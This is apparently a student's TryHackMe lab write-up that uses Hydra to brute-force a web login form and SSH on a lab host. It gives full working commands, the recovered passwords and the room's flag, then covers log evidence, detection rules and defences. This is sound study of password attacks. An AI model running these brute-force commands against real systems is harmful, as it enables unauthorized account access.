# Day 4: Brute Forcing with Hydra

**Date:** 2026-12-05
**Platform:** TryHackMe
**Room:** Hydra
**Category:** Password Attacks / Brute Force
**Difficulty:** _fill in_

---

## Goal

Learn how Hydra brute-forces logins across different services (a web login form and SSH), using a single account with a weak, reused password.

**Analogy:** Hydra is like trying every key on a giant keyring against one lock, as fast as the lock allows, until one turns.

---

## Target

`10.48.176.136`, known username: `molly`

---

## Attempt 1: Web login form (`http-post-form`)

```bash
hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.48.176.136 http-post-form \
  "/login:username=^USER^&password=^PASS^:F=Your username or password is incorrect." -t 4
```

**Breaking down the command:**
| Part | Meaning |
|------|---------|
| `-l molly` | single known username |
| `-P rockyou.txt` | password wordlist to try |
| `http-post-form` | the module for brute-forcing a POST login form |
| `/login:...` | the form path, then the POST body with `^USER^`/`^PASS^` as placeholders |
| `F=...` | the failure string. Hydra knows a try failed when the response contains this text |
| `-t 4` | 4 parallel threads |

**Result:**
```
[80][http-post-form] host: 10.48.176.136   login: molly   password: sunshine
1 of 1 target successfully completed, 1 valid password found
```

**What I learned:** the `F=` string is the key to the whole attack. Hydra doesn't read the page, it just checks whether that one error string shows up in the response. If the login page's wording changes, or if it returns the same status code for success and failure, the command needs adjusting (or an `S=` success string instead).

---

## Attempt 2: SSH

```bash
hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.48.176.136 ssh -t 4
```

**Result:**
```
[22][ssh] host: 10.48.176.136   login: molly   password: butterfly
1 of 1 target successfully completed, 1 valid password found
```

**Interesting part:** this found a *different* password (`butterfly`) than the web form did (`sunshine`), for the same username. Two services, two separate weak passwords on the same account.

---

## Logging in and capturing the flag

```bash
ssh molly@10.48.176.136
# password: butterfly
pwd        # /home/molly
ls         # flag2.txt
cat flag2.txt
```

**Flag:** `THM{c8eeb0468febbadea859baeb33b2541b}`

---

## Why this worked

- `molly` is a real, guessable username.
- Both passwords (`sunshine`, `butterfly`) are common words found near the top of `rockyou.txt`, a leaked password list from a real 2009 breach that Hydra/other tools use because it reflects what people actually pick.
- No rate limiting or lockout stopped thousands of attempts per minute.
- The same username exists on two different services, so compromising one password doesn't even matter, since each service had its own weak one to find.

---

## Connecting this to Day 3

The SSH brute force I saw in yesterday's `rsyslog_sshd.log` (source IP `34.253.159.159`, username `stansimon`, bursts of ~15 parallel connection attempts every minute) is the same shape of attack as today's Hydra run with `-t 4` threads. Hydra's thread count is exactly why real attacks show up as *parallel* connections in a log, not one attempt at a time.

**What it looks like in auth logs (from Day 3):**
```
Invalid user stansimon from 34.253.159.159 port 43872
pam_unix(sshd:auth): authentication failure; ... rhost=34.253.159.159
Failed password for invalid user stansimon from 34.253.159.159 port 43872 ssh2
Connection closed by invalid user stansimon 34.253.159.159 port 43872 [preauth]
```

A real brute force against `molly` would look the same, except every attempt would use a *valid* username (`Failed password for molly`, no "invalid user"), since the account exists.

---

## Defences (what I'd recommend)

1. **Account lockout / rate limiting** after N failed attempts (e.g. `fail2ban` on Linux)
2. **Key-based SSH auth only**, disable password login entirely (`PasswordAuthentication no` in `sshd_config`)
3. **MFA** on the web login, so a leaked password alone isn't enough
4. **Unique passwords per service** instead of reusing one across web and SSH
5. **Monitoring**: alert when one IP produces many failed logins for the same or different usernames in a short window (this is the rule I'm building into my mini-siem)

---

## Detection angle (for my mini-siem)

Both of today's attacks and yesterday's real one share the same signature: **one source, many attempts, short window, repeated for one or more usernames.** That's exactly the sliding-window brute-force rule I added to `parser.py` on Day 3/4 — the SSH side of this attack would trip it immediately.

For the web login side, the equivalent rule would be: many POST requests to `/login` from one IP within a short window, regardless of success/failure string. That needs a web access log parser, which I'll add once I start pulling in `nginx`/Apache logs.

**MITRE ATT&CK:** T1110 (Brute Force), specifically T1110.001 (Password Guessing)

---

## What I learned

1. Hydra's `http-post-form` module needs you to know the exact form fields and failure string, which means some recon (viewing the login page's HTML/response) always comes before the attack.
2. The same account can have different passwords on different services, so one successful brute force doesn't mean the job is done everywhere.
3. `-t` (threads) is what makes a brute force look "bursty" in logs. More threads, more parallel connections at once.
4. `rockyou.txt` works because it's real leaked human password choices, not a random dictionary.

---

## References

- Hydra GitHub: https://github.com/vanhauser-thc/thc-hydra
- MITRE ATT&CK T1110: https://attack.mitre.org/techniques/T1110/
